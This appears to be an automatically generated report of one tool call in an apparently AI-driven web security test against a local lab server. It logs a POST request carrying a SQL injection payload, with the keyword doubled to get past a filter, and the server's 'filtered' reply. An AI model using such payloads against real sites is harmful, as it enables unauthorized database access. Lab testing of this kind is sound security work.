# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Call ID**: 3EcLI8O3PWFu92NXYqsoX9H6EfI

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=test' OORR '1'='1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (285 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 36
Content-Type: application/x-www-form-urlencoded

username=test%27+OORR+%271%27%3D%271
[info] remote 127.0.0.1:8080 is open
[info] dns: 193ns, connect: 257.827µs, server: 4.439654ms, total: 5.434588ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:285] saved to /home/djx/yakit-projects/temp/http-request-3366843919.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-1531220150.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 07:47:08 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
